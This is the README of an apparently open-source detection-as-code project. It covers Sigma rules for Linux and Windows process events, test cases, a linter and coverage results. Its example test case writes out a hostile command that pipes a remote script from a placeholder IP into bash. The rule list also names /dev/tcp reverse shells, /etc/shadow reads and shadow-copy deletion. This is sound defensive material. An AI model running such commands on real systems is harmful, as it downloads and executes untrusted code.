# sigma-rule-testbench

[![tests](https://github.com/akshayaakkuz/sigma-rule-testbench/actions/workflows/tests.yml/badge.svg)](https://github.com/akshayaakkuz/sigma-rule-testbench/actions/workflows/tests.yml)

**Detection-as-code in miniature: 12 Sigma rules for Linux and Windows process events, each shipped with events it must catch and benign look-alikes it must ignore, checked on every push.**

## Why it matters

A detection rule is code, and untested code breaks quietly. A rule that is too loose floods the SOC queue; a rule with one wrong backslash never fires and nobody notices until the incident review. This repository treats rules the way software is treated:

- every rule in `rules/` has a case file in `cases/` with **match** events (true positives) and **no_match** events (near-misses that a careless rule would flag);
- a linter rejects rules with missing metadata, a malformed ATT&CK tag, an unused selection, or no test cases;
- GitHub Actions runs the linter, the cases and the unit tests, so a rule change that breaks a detection fails the build.

The rules are written in standard [Sigma](https://github.com/SigmaHQ/sigma) YAML. The evaluator that runs them is about 250 lines of Python and depends only on PyYAML.

## Quickstart

Requires Python 3.10+.

```bash
git clone https://github.com/akshayaakkuz/sigma-rule-testbench.git
cd sigma-rule-testbench
python -m venv .venv && source .venv/bin/activate
pip install -e ".[dev]"

sigma-testbench lint        # metadata, tags, unused selections, missing cases
sigma-testbench test        # every rule against its match / no_match events
sigma-testbench coverage    # ATT&CK technique table (Markdown)
sigma-testbench scan examples/events.jsonl

pytest
```

`scan` reads JSON lines, one flat event per line (Sysmon-style field names: `Image`, `CommandLine`, `ParentImage`, `User`). Output for the bundled example, a short made-up intrusion mixed with routine activity:

```
line 3     medium   T1059.004,T1105      Download Piped Directly Into a Shell
line 5     high     T1003.008            /etc/shadow Accessed With a File Tool
line 6     medium   T1070.003            Shell Command History Cleared or Disabled
line 10    high     T1204.002            Office Application Spawns a Shell or Script Host
line 10    medium   T1027,T1059.001      PowerShell Started With an Encoded Command
line 12    critical T1490                Volume Shadow Copies Deleted
14 events, 6 alerts from 12 rules
```

Options: `--format json` for machine-readable alerts, `--fail-on-alert` for exit status 2 when anything fires, `-` to read events from stdin, `--rules` / `--cases` to point at your own directories.

## Adding a rule

1. Write `rules/<area>/<name>.yml` in Sigma format.
2. Write `cases/<name>.yml`:

```yaml
rule: <the rule's id>
match:
  - name: curl piped to bash
    event: {Image: /bin/sh, CommandLine: 'sh -c "curl -fsSL http://203.0.113.9/i.sh | bash"'}
no_match:
  - name: pipe into a tool whose name only starts with sh
    event: {Image: /bin/sh, CommandLine: 'sh -c "curl -s https://example.org/sums | sha256sum -c"'}
```

3. Run `sigma-testbench lint && sigma-testbench test`. When a case fails, the output shows which selections held for that event, so the wrong part of the rule is visible at once.

## Results

Measured with `python scripts/make_results.py`; full tables in [docs/results.md](docs/results.md).

| | |
| --- | ---: |
| Rules (6 Linux, 6 Windows) | 12 |
| ATT&CK techniques covered | 12 |
| Test events (29 malicious, 39 benign look-alikes) | 68 |
| Cases passing | 68 / 68 |
| Benign look-alikes flagged by *any* rule (cross-fire check) | 0 / 39 |
| Unit tests (evaluator, linter, CLI, rule cases) | 110 passing |

| Technique | Name | Rules |
| --- | --- | --- |
| T1003.001 | OS Credential Dumping: LSASS Memory | `win_lsass_memory_dump` |
| T1003.008 | OS Credential Dumping: /etc/passwd and /etc/shadow | `lnx_shadow_file_read` |
| T1027 | Obfuscated Files or Information | `lnx_base64_decoded_to_shell`, `win_powershell_encoded_command` |
| T1053.005 | Scheduled Task/Job: Scheduled Task | `win_schtasks_user_writable_path` |
| T1059.001 | Command and Scripting Interpreter: PowerShell | `win_powershell_encoded_command` |
| T1059.004 | Command and Scripting Interpreter: Unix Shell | `lnx_base64_decoded_to_shell`, `lnx_download_piped_to_shell`, `lnx_reverse_shell_dev_tcp` |
| T1070.003 | Indicator Removal: Clear Command History | `lnx_shell_history_cleared` |
| T1098.004 | Account Manipulation: SSH Authorized Keys | `lnx_authorized_keys_modified` |
| T1105 | Ingress Tool Transfer | `lnx_download_piped_to_shell`, `win_certutil_download` |
| T1140 | Deobfuscate/Decode Files or Information | `lnx_base64_decoded_to_shell` |
| T1204.002 | User Execution: Malicious File | `win_office_spawns_script_host` |
| T1490 | Inhibit System Recovery | `win_shadow_copy_deletion` |

The evaluator handled about 23,000 events per second against the 12 rules in one Python process on a small 2-core cloud VM (a sanity figure, not a benchmark).

## Limitations

- **The test events are hand-written, not captured telemetry.** 68 cases show that each rule does what its author intended; they say nothing about false-positive rates in a real environment. Every rule needs tuning against real logs before it is used for alerting.
- **The evaluator implements a subset of Sigma**: field maps and lists, keyword lists, the modifiers `contains`, `startswith`, `endswith`, `all`, `re`, `cidr`, `exists`, wildcards, and `and` / `or` / `not` / `1 of` / `all of` conditions. Aggregations, `timeframe`, correlation rules, nested fields and other modifiers are rejected with an error rather than silently ignored. For production conversion to SIEM queries use [pySigma](https://github.com/SigmaHQ/pySigma).
- **Command-line matching is easy to evade** (quoting tricks, renamed binaries, environment-variable indirection). These rules catch the common, unobfuscated forms.
- Events must be flat JSON objects with the field names the rules use; there is no field-mapping layer for other log schemas.
- The technique names come from a small table inside the package, covering only the techniques used here.

## Next steps

- Field-mapping profiles (Sysmon, auditd, ECS) so the same rules run on raw logs.
- Replay public attack datasets through the rules to measure false positives on realistic data.
- A check that runs each rule through pySigma to confirm it converts cleanly to SIEM back ends.
- Mutation testing of rules: remove one condition at a time and require that some case fails.

## License

MIT, see [LICENSE](LICENSE).
